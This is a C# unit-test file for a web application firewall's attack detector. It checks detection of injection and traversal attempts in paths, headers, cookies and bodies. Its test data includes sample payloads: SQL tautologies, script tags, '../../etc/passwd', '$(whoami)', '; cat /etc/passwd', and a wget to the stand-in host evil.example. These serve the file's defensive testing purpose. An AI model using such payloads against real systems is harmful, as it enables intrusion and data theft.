using System.Text;
using FASoft.Waf.Core.Configuration;
using FASoft.Waf.Engine.Detection;
using FASoft.Waf.UnitTests.Engine;

namespace FASoft.Waf.UnitTests.Detection;

public class AttackDetectorTests
{
    private static AttackDetector Detector(Action<AttackDetectionSettings>? configure = null)
    {
        var settings = new AttackDetectionSettings();
        configure?.Invoke(settings);
        return new AttackDetector(settings);
    }

    private static FakeRequest Request(string path = "/", string query = "", params (string Name, string Value)[] headers)
    {
        var request = new FakeRequest { Path = path, QueryString = query };
        foreach (var (name, value) in headers)
        {
            request.Headers[name] = value;
        }

        return request;
    }

    private static RequestBody Body(string contentType, string content) => new(contentType, Encoding.UTF8.GetBytes(content));

    [Fact]
    public void Clean_request_has_no_finding()
    {
        var request = Request("/products/42", "color=red&size=m", ("User-Agent", "Mozilla/5.0"), ("Cookie", "session=abc; theme=dark"), ("Referer", "https://example.com/"));

        Assert.Null(Detector().Inspect(request));
    }

    [Fact]
    public void Finding_names_category_signature_location_and_parameter()
    {
        var finding = Detector().Inspect(Request("/search", "page=2&q=1%27%20OR%20%271%27%3D%271"));

        Assert.NotNull(finding);
        Assert.Equal(AttackCategory.SqlInjection, finding.Category);
        Assert.Equal("sqli-quoted-tautology", finding.SignatureId);
        Assert.Equal(RequestLocation.QueryString, finding.Location);
        Assert.Equal("q", finding.Name);
        Assert.Contains("' or '1'='1", finding.Snippet, StringComparison.Ordinal);
    }

    [Fact]
    public void Query_parameter_names_are_inspected_too()
    {
        var finding = Detector().Inspect(Request("/", "%3Cscript%3E=1"));

        Assert.Equal(AttackCategory.CrossSiteScripting, finding?.Category);
    }

    [Fact]
    public void Path_is_inspected()
    {
        Assert.Equal(AttackCategory.PathTraversal, Detector().Inspect(Request("/static/../../etc/passwd"))?.Category);
    }

    [Fact]
    public void Each_cookie_is_inspected()
    {
        var finding = Detector().Inspect(Request(headers: ("Cookie", "theme=dark; pref=<script>alert(1)</script>")));

        Assert.Equal((AttackCategory.CrossSiteScripting, RequestLocation.Cookie, "pref"), (finding!.Category, finding.Location, finding.Name));
    }

    [Fact]
    public void Referer_is_inspected()
    {
        var finding = Detector().Inspect(Request(headers: ("Referer", "https://x.example/?q=' or 1=1--")));

        Assert.Equal((AttackCategory.SqlInjection, "Referer"), (finding!.Category, finding.Name));
    }

    [Fact]
    public void Scanner_user_agent_is_detected()
    {
        var finding = Detector().Inspect(Request(headers: ("User-Agent", "sqlmap/1.7")));

        Assert.Equal((AttackCategory.BadUserAgent, RequestLocation.Header, "User-Agent"), (finding!.Category, finding.Location, finding.Name));
    }

    [Theory]
    [InlineData("X-Custom", "<script>alert(1)</script>", AttackCategory.CrossSiteScripting)]
    [InlineData("X-Api-Version", "' OR '1'='1", AttackCategory.SqlInjection)]
    [InlineData("Content-Type", "text/plain; $(whoami)", AttackCategory.CommandInjection)]
    [InlineData("Accept-Language", "../../etc/passwd", AttackCategory.PathTraversal)]
    [InlineData("Referer", "https://x.example/; wget http://evil.example/x", AttackCategory.CommandInjection)]
    [InlineData("Authorization", "Bearer x' or 1=1--", AttackCategory.SqlInjection)]
    public void Every_header_is_inspected_for_every_category(string name, string value, AttackCategory expected)
    {
        var finding = Detector().Inspect(Request(headers: (name, value)));

        Assert.Equal((expected, RequestLocation.Header, name), (finding?.Category, finding?.Location, finding?.Name));
    }

    [Theory]
    [InlineData("..%2F..%2Fetc%2Fpasswd", AttackCategory.PathTraversal)]
    [InlineData("x%3B%20wget%20evil.example%2Fx", AttackCategory.CommandInjection)]
    public void Cookies_are_inspected_for_every_category(string value, AttackCategory expected)
    {
        var finding = Detector().Inspect(Request(headers: ("Cookie", "session=abc; pref=" + value)));

        Assert.Equal((expected, RequestLocation.Cookie, "pref"), (finding?.Category, finding?.Location, finding?.Name));
    }

    [Fact]
    public void Header_names_are_inspected_too()
    {
        var finding = Detector().Inspect(Request(headers: ("X-'or'1'='1", "x")));

        Assert.Equal((AttackCategory.SqlInjection, RequestLocation.Header), (finding?.Category, finding?.Location));
    }

    [Theory]
    [InlineData("Host")]
    [InlineData("Content-Length")]
    [InlineData("Transfer-Encoding")]
    [InlineData("Connection")]
    [InlineData("X-Forwarded-For")]
    [InlineData("x-forwarded-proto")]
    [InlineData("X-Forwarded-Host")]
    [InlineData("X-Forwarded-Prefix")]
    [InlineData("Forwarded")]
    [InlineData(":path")]
    public void Headers_the_gateway_checks_or_overwrites_are_not_inspected(string name) =>
        Assert.Null(Detector().Inspect(Request(headers: (name, "<script>alert(1)</script>"))));

    [Fact]
    public void Attack_tool_user_agents_are_only_checked_in_the_user_agent()
    {
        Assert.Equal(AttackCategory.BadUserAgent, Detector().Inspect(Request(headers: ("User-Agent", "sqlmap/1.7")))?.Category);
        Assert.Null(Detector().Inspect(Request(headers: ("X-Tool", "sqlmap/1.7"))));
    }

    [Fact]
    public void Header_values_are_inspected_up_to_the_limit()
    {
        var padding = new string('a', AttackDetector.MaxHeaderValueLength - 20);

        Assert.NotNull(Detector().Inspect(Request(headers: ("X-Data", padding + " <script>"))));
        Assert.Null(Detector().Inspect(Request(headers: ("X-Data", padding + new string('a', 30) + " <script>"))));
    }

    [Fact]
    public void Ordinary_browser_headers_are_not_flagged()
    {
        var request = Request("/", "",
            ("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8"),
            ("Accept-Language", "nl-BE,nl;q=0.9,en;q=0.8"),
            ("Accept-Encoding", "gzip, deflate, br, zstd"),
            ("Sec-CH-UA", "\"Google Chrome\";v=\"131\", \"Chromium\";v=\"131\", \"Not_A Brand\";v=\"24\""),
            ("Sec-Fetch-Site", "same-origin"),
            ("If-None-Match", "W/\"5e15153d-120f\""),
            ("Authorization", "Bearer eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.abc-def_ghi"),
            ("Cookie", "_ga=GA1.1.123.456; CookieConsent={stamp:%27-1%27%2Cnecessary:true%2Cregion:%27be%27}"));

        Assert.Null(Detector().Inspect(request));
    }

    [Fact]
    public void Categories_can_be_switched_off()
    {
        var request = Request("/", "q=<script>alert(1)</script>");

        Assert.Null(Detector(s => s.CrossSiteScripting = false).Inspect(request));
        Assert.Null(Detector(s => s.Enabled = false).Inspect(request));
        Assert.False(Detector(s => s.Enabled = false).IsEnabled);
    }

    [Fact]
    public void Exclusion_turns_off_all_categories_under_a_path()
    {
        var detector = Detector(s => s.Exclusions.Add(new DetectionExclusion { PathPrefix = "/cms/editor" }));

        Assert.Null(detector.Inspect(Request("/cms/editor/save", "html=<script>x</script>")));
        Assert.NotNull(detector.Inspect(Request("/cms/editorx", "html=<script>x</script>")));   // whole segments only
        Assert.NotNull(detector.Inspect(Request("/other", "html=<script>x</script>")));
    }

    [Fact]
    public void Exclusion_can_be_limited_to_categories_and_routes()
    {
        var exclusion = new DetectionExclusion { PathPrefix = "/" };
        exclusion.Categories.Add(AttackCategory.CrossSiteScripting);
        exclusion.Routes.Add("website");
        var detector = Detector(s => s.Exclusions.Add(exclusion));

        Assert.Null(detector.Inspect(Request("/", "x=<script>x</script>") with { RouteName = "website" }));
        Assert.NotNull(detector.Inspect(Request("/", "x=' or 1=1--") with { RouteName = "website" }));       // other category
        Assert.NotNull(detector.Inspect(Request("/", "x=<script>x</script>") with { RouteName = "api" }));   // other route
    }

    [Fact]
    public void Body_is_ignored_unless_enabled()
    {
        Assert.Null(Detector(s => s.InspectBody = false).Inspect(Request(), Body("text/plain", "<script>alert(1)</script>")));
    }

    [Fact]
    public void Form_body_fields_are_inspected()
    {
        var finding = Detector(s => s.InspectBody = true).Inspect(Request(), Body("application/x-www-form-urlencoded; charset=utf-8", "user=admin&pass=x%27+or+%271%27%3D%271"));

        Assert.Equal((AttackCategory.SqlInjection, RequestLocation.Body, "pass"), (finding!.Category, finding.Location, finding.Name));
    }

    [Fact]
    public void Json_string_values_are_inspected_individually()
    {
        var detector = Detector(s => s.InspectBody = true);

        var finding = detector.Inspect(Request(), Body("application/json", """{"name":"x","comment":"<img src=x onerror=alert(1)>"}"""));
        Assert.Equal((AttackCategory.CrossSiteScripting, "comment"), (finding!.Category, finding.Name));

        // JSON's own quotes and separators must not look like SQL injection.
        Assert.Null(detector.Inspect(Request(), Body("application/json", """{"a":"x","or":"y","b":1,"c":"1","d":[1,2],"e":{"f":"O'Brien"}}""")));
    }

    [Fact]
    public void Truncated_json_falls_back_to_text_inspection()
    {
        var finding = Detector(s => s.InspectBody = true).Inspect(Request(), Body("application/json", """{"q":"<script>alert(1)</scr"""));

        Assert.Equal(AttackCategory.CrossSiteScripting, finding?.Category);
    }

    [Fact]
    public void Plain_text_and_xml_bodies_are_inspected_whole()
    {
        var detector = Detector(s => s.InspectBody = true);

        Assert.NotNull(detector.Inspect(Request(), Body("text/plain", "; cat /etc/passwd")));
        Assert.NotNull(detector.Inspect(Request(), Body("application/xml", "<a><script>alert(1)</script></a>")));
    }

    [Fact]
    public void Text_with_a_binary_type_is_still_inspected()
    {
        // Before step 62 the declared type decided; a backend may read the body whatever its type says.
        Assert.NotNull(Detector(s => s.InspectBody = true).Inspect(Request(), Body("image/png", "<script>alert(1)</script>")));
    }

    [Fact]
    public void Every_signature_has_a_unique_id_and_compiles()
    {
        Assert.Equal(AttackSignatures.All.Count, AttackSignatures.All.Select(s => s.Id).Distinct().Count());
        Assert.All(AttackSignatures.All, s => Assert.NotNull(new System.Text.RegularExpressions.Regex(s.Pattern, System.Text.RegularExpressions.RegexOptions.NonBacktracking)));
        // Every category has signatures, except header injection: a code check (it needs the line breaks).
        Assert.Equal(
            Enum.GetValues<AttackCategory>()
                .Where(c => c is not (AttackCategory.HeaderInjection or AttackCategory.MailInjection or AttackCategory.ServerSideRequestForgery or AttackCategory.RemoteFileInclusion or AttackCategory.Custom)).Order(),
            AttackSignatures.All.Select(s => s.Category).Distinct().Order());
    }

    /// <summary>
    /// A classic catastrophic-backtracking input must take time proportional to its length. Checked by growth
    /// (8x the input may take at most ~40x the time) rather than a wall-clock budget, so a slow or busy CI
    /// machine does not make the test flaky; exponential backtracking would exceed it by orders of magnitude.
    /// </summary>
    [Fact]
    public void Very_long_input_is_handled_in_linear_time()
    {
        var detector = Detector();
        static string Evil(int repeats) => "'" + string.Concat(Enumerable.Repeat("or a", repeats)) + "!";

        // Warm-up: the non-backtracking engine builds its matcher lazily on first use; don't measure that.
        detector.InspectValue(Evil(1_000), RequestLocation.QueryString);

        var small = Fastest(() => detector.InspectValue(Evil(5_000), RequestLocation.QueryString));
        var large = Fastest(() => detector.InspectValue(Evil(40_000), RequestLocation.QueryString));

        Assert.True(large < TimeSpan.FromSeconds(30), $"160 KB input took {large}");
        Assert.True(
            large <= (small * 8 * 5) + TimeSpan.FromMilliseconds(100),
            $"Not linear: 20 KB took {small.TotalMilliseconds:F1} ms, 160 KB took {large.TotalMilliseconds:F1} ms");
    }

    /// <summary>Best of three runs, to filter out scheduling noise.</summary>
    private static TimeSpan Fastest(Action action)
    {
        var best = TimeSpan.MaxValue;
        for (var i = 0; i < 3; i++)
        {
            var watch = System.Diagnostics.Stopwatch.StartNew();
            action();
            watch.Stop();
            best = watch.Elapsed < best ? watch.Elapsed : best;
        }

        return best;
    }
}
